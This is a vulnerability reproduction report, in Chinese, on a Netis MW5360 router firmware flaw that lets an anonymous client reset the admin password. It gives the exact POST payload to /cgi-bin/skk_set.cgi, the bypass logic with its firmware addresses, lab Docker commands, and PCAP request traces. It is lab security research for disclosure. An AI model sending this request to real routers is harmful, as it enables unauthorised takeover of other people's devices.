# VULN-mw5360-11-unauth-passwd-change —— Netis MW5360 V1.0.1.7563 未授权修改管理员口令（复现报告）

## 1. 结论

**复现结果：PASS**

匿名 HTTP 客户端（自始至终不带任何 Cookie，`skk_get.cgi routerState` 返回 `login_flag":"0"`）向
`/cgi-bin/skk_set.cgi` 发一个 POST：

```
mode_name=skk_set&app=passwd&passwd_set=passwd_set
&password=<base64(新口令)>&new_pwd_confirm=<base64(新口令)>&wl_link=0
```

即可把路由器管理员口令改掉。验证不靠 `skk_set.cgi` 自己的响应，而是通过 `login.cgi` 端到端确认：
写入前 `login.cgi` 用新口令登录返回 `["21"]`（拒绝），写入后返回 `["SUCCESS", "<31 字符 session>"]`，
且出厂空口令登录从 `["SUCCESS", ...]` 变成 `["21"]`。

- 证据：`evidence/VULN-mw5360-11-unauth-passwd-change.pcap`
- 帧数：102
- sha256：`18ebf47a476748e6b36f36f1bf55baccc7e26f8d2fd75c2161d08461cc66c4e4`
- nonce：`RV-371aed675210b1dffce481b3`（PCAP 原始字节中出现 7 次，本次验证运行的流量）
- CVSS 3.1：`CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H` = **9.8 Critical**
  （网络可达、无需认证、无交互，直接写管理员口令/取得管理员权限，机密性与完整性均 High）

## 2. 前置条件与边界

- 出厂默认 MIB 状态（镜像刚启动、未做过任何配置）。实验室容器按默认启动，只发布 80/tcp。
- `check_login()`（0x4214fc）在无 Cookie 时 `login_flag=0`；随后 `IGD_GetCgiHandler()`（0x407900）
  按 `IGD_CGI_FUN_MAP`（0x43a8c0）查表。`skk_set.cgi -> skk_set 0x419790` 的 flags 是 **1**（不是
  flags==2 的免登录表项），本应要求登录。但默认 MIB 下还有两条旁路：
  `if (*(u8 *)(pMib+0xbe) != 1) return handler;` 与 `if (*(s8 *)(pMib+0xe1) == 0) return handler;`。
  在默认状态下该条件成立 → `skk_set.cgi` 在**完全无 session** 的情况下进入 handler。
- 该未授权访问与「默认空口令」无关：在同一容器里把管理员口令改成非空值之后，匿名 `skk_set.cgi`
  仍能再次改口令（实测连续改过 4 次：NewPass123 → AnotherPass456 → ThirdPass789 → FourthPass000）。
- 边界：没有反编译 `pMib+0xbe` / `pMib+0xe1` 这两个字节对应的具体配置项，也没有找到能通过 UI
  把旁路关掉的配置路径；如果某些固件版本的默认 MIB 让 `*(pMib+0xbe)==1 且 *(pMib+0xe1)!=0`，
  该表项会走到 `printf("[ \"%d\" ]")` 拒绝分支。实验室镜像的默认状态不满足这一条件。
- 只验证了 `passwd_set` 一个 setter 的写效果；`skk_set.cgi` 表中其余 setter 是否同样可达未穷举
  （同一条 flags==1 旁路下推测同样可达，但不在本条证据范围）。

## 3. 复现环境

- 镜像：`netis-mw5360:1.0.1.7563`（tag 自发现），digest
  `sha256:5c7166bbbf3e0e7c88cf9bd294a8323d1c5148f0be3089709d6fc4891f413ebc`
- 固件：`netis.cgi.mips` sha256
  `2dd2ebf0a577d1d196d2768bbb4f9a2ba6a52bacb23cef6e5729421996c2025f`（厂商 rootfs 原样）
- 启动：`docker run -itdP --name mw5360_auth <image>`（只用 80/tcp，端口由 `docker port` 现查；
  本轮为 `0.0.0.0:56216->80/tcp`）
- 观测点：宿主机 `lo0` 抓包（`tcp port 56216`），PoC 只走 127.0.0.1，禁用了 HTTP 代理。

## 4. 可重跑步骤

```bash
IMG=$(docker images --format '{{.Repository}}:{{.Tag}}' | grep -E 'netis-mw5360:1\.0\.1\.7563$' | head -1)
docker run -itdP --name mw5360_auth "$IMG"
PORT=$(docker port mw5360_auth 80/tcp | sed 's/.*://')
# 等 /login.html 返回 200 后：
export PATH=/Users/xuan/SEC/chat/netis_mw5360_1.0.1.7563_build/work/bin:$PATH
cd /Users/xuan/SEC/chat/netis_mw5360_1.0.1.7563
bash /Users/xuan/SEC/yixuan_skills/vul/kit/scripts/repro-verify.sh \
    poc/vuln-mw5360-11-unauth-passwd-change.py \
    --target http://127.0.0.1:$PORT \
    --cve VULN-mw5360-11-unauth-passwd-change \
    --iface lo0 --capture-port $PORT --max-secs 30 --json
```

PoC 自带对照组，要求**全新容器**（因为第 2 步要求「待设置的口令当前是错的」，第 5 步要求「空口令
当前仍被接受」）。重复验证用同一个 nonce 时也要换新容器。

同一 nonce 复跑（不重抓包，走已有 PCAP 核对 nonce）：

```bash
bash /Users/xuan/SEC/yixuan_skills/vul/kit/scripts/repro-verify.sh \
    poc/vuln-mw5360-11-unauth-passwd-change.py --target http://127.0.0.1:$PORT2 \
    --cve VULN-mw5360-11-unauth-passwd-change --nonce RV-371aed675210b1dffce481b3 \
    --update-manifest
```

## 5. 判定依据

### 5.1 PCAP

- 文件：`evidence/VULN-mw5360-11-unauth-passwd-change.pcap`，102 帧，sha256 见 §1
- nonce `RV-371aed675210b1dffce481b3` 在 PCAP 原始字节中出现 7 次（每个 HTTP 请求的
  `X-Repro-Nonce` 请求头 + URL 里的 base64 口令 `AuthPw-RV-371...`）
- `tshark -r ... -Y 'http.request'`：

```
 5  GET   /cgi-bin/skk_get.cgi?mode_name=skk_get&wl_link=0&app=routerState
31  GET   /cgi-bin/login.cgi?password=QXV0aFB3LVJWLTM3MWFlZDY3NTIxMGIxZGZmY2U0ODFiMw%3D%3D
44  POST  /cgi-bin/skk_set.cgi
57  GET   /cgi-bin/login.cgi?password=QXV0aFB3LVJWLTM3MWFlZDY3NTIxMGIxZGZmY2U0ODFiMw%3D%3D
70  POST  /cgi-bin/skk_set.cgi
83  GET   /cgi-bin/login.cgi?password=QXV0aFB3LVJWLTM3MWFlZDY3NTIxMGIxZGZmY2U0ODFiMw%3D%3D
95  GET   /cgi-bin/login.cgi
```

7 个响应全部 200；整段会话没有任何 `Cookie:` 头（PoC 从不发送 Cookie）。

### 5.2 PoC 每项断言（`repro-verify.sh --json` 判 PASS，exit_code=0）

```
[PASS] context: anonymous client sees login_flag=0
[PASS] baseline: login with the target password is rejected        -> ["21"]
[PASS] control: misspelled passwd_set key rejected and password unchanged
          -> skk_set 响应 ["-1"]；再用新口令登录 ["21"]
[PASS] trigger: anonymous skk_set.cgi passwd_set accepted          -> ["SUCCESS"]
[PASS] verify: login with the new password succeeds and returns a session
          -> ["SUCCESS", "<31 字符 session>"]
[PASS] verify: shipped empty password is no longer accepted       -> ["21"]
```

口令 `AuthPw-RV-371aed675210b1dffce481b3`（随 nonce 每轮不同，避免「本来就是这个口令」的假阳性）。

### 5.3 关键响应字节

```
写入前  GET /cgi-bin/login.cgi?password=<b64(AuthPw-RV-...)>
        200  ["21"]
写入    POST /cgi-bin/skk_set.cgi   (无 Cookie)
        mode_name=skk_set&app=passwd&passwd_set=passwd_set
        &password=<b64>&new_pwd_confirm=<b64>&wl_link=0
        200  ["SUCCESS"]
写入后  GET /cgi-bin/login.cgi?password=<b64(AuthPw-RV-...)>
        200  ["SUCCESS", "<31 字符 session>"]
写入后  GET /cgi-bin/login.cgi      (无 password 参数，即出厂空口令路径)
        200  ["21"]
```

### 5.4 静态依据（`netis.cgi.mips`，MIPS32-LE，base 0x400000）

- `IGD_GetCgiHandler` 0x407900：遍历 `IGD_CGI_FUN_MAP`（0x43a8c0，12 字节 `{name, handler, flags}`）：
  已登录 → 放行；`flags & 2` → 放行；`*(u8*)(pMib+0xbe) != 1` → 放行；`*(s8*)(pMib+0xe1) == 0` → 放行；
  否则 `printf("[ \"%d\" ]")` 拒绝。
- 表项 `skk_set.cgi` → handler `skk_set` 0x419790，flags = **1**（需要登录，非免登录表项）。
- `skk_set` 0x419790 → `loop_set`（0x4193b4），传入表 0x43b2a0，表项 20 字节步长。
  第 52 项名字为 `passwd_set`，字段 4 为 0 → 走 `setTblList` 0x41653c（`apmib_sem_lock` 保护）。
- `login` 0x421858：`Base64decode(password)` → `apmib_get(0x15e)` → `strcmp` → 相等则
  `set_login_time()` 0x421680 发 31 字符 session；不等返回 `["21"]`。
- 结论：`passwd_set` 改的正是 `login.cgi` 比较的那个管理员口令（两端点都落在 apmib 0x15e 一侧，
  实测闭环可证）。

## 6. 对照表

| 步骤 | 请求 | 结果 | 说明 |
|---|---|---|---|
| 上下文 | `GET skk_get.cgi...routerState`（无 Cookie） | `login_flag":"0"` | 确认匿名态 |
| 基线 | `GET login.cgi?password=<b64(新口令)>` | `["21"]` | 新口令当前不是口令 |
| 阴性对照 | `POST skk_set.cgi` 用错表键 `passwdset_typo` | `["-1"]`，登录仍 `["21"]` | 不是「任何 POST 都成功」 |
| 触发 | `POST skk_set.cgi` 用正确表键 `passwd_set=passwd_set`（无 Cookie） | `["SUCCESS"]` | 写口令 |
| 验证 | `GET login.cgi?password=<b64(新口令)>` | `["SUCCESS", <session>]` | 写入口令生效、可登录 |
| 验证 | `GET login.cgi`（无 password 参数 = 出厂空口令路径） | `["21"]` | 旧口令已失效，不是「都能登」 |

## 7. 没测的部分 / 边界

- 未在真实路由器的 WAN 侧验证（实验室容器只把 80/tcp 映射到宿主；未做端口转发/远程可达测试）。
  按代码路径 `skk_set.cgi` 与 `login.cgi` 同一套分发逻辑，WAN 暴露与否取决于路由器是否开放远程
  管理页面，本轮没有测这一前端条件。
- 未穷举 `skk_set.cgi` 表内其余 setter（同一条 flags==1 旁路下推测同样可达）。
- `pMib+0xbe` / `pMib+0xe1` 对应的具体配置项未反编译确认；未测「把这两个字节设成拒绝值」的
  配置路径。实验室默认状态满足放行条件。
- 未测试修补是否只需修 `IGD_GetCgiHandler` 的旁路判断，还是也要收紧 `skk_set` 内部。

## 8. 参考

- 复现 PoC：`poc/vuln-mw5360-11-unauth-passwd-change.py`
- 证据：`evidence/VULN-mw5360-11-unauth-passwd-change.pcap`
- 同镜像相关条目：`CVE-2026-144285`（隐藏表项免登录）、`VULN-mw5360-01..04`（命令注入）
